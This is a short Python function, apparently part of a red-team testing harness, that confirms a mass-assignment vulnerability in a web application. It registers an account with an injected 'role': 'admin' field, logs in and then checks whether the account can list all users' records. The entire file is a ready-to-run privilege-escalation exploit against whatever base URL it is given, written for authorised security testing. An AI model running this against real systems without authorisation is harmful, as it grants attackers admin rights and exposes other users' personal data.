import secrets

from redteam.transport.client import TransportClient


def verify_mass_assignment_role(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms mass assignment only when a self-registered account that sent
    role=admin in the registration request actually behaves as admin
    afterward (can list all users) — not merely that registration succeeded.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)
    email = f"massassign_{suffix}@example.com"
    password = "Password123!"

    register = client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "admin"},
    )
    print("REGISTER:", register.status_code, register.text[:300])

    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    token = login.json()["authentication"]["token"]

    # The real proof: does this self-declared "admin" actually get admin-only data?
    resp = client.request(
        "GET", f"{base_url}/api/Users/",
        headers={"Authorization": f"Bearer {token}"},
    )
    body = resp.text
    confirmed = (
        resp.status_code == 200
        and '"data"' in body
        and body.count('"email"') > 1
    )

    client.close()
    return {
        "confirmed": confirmed,
        "register_status": register.status_code,
        "access_status": resp.status_code,
        "body_preview": body[:300],
    }
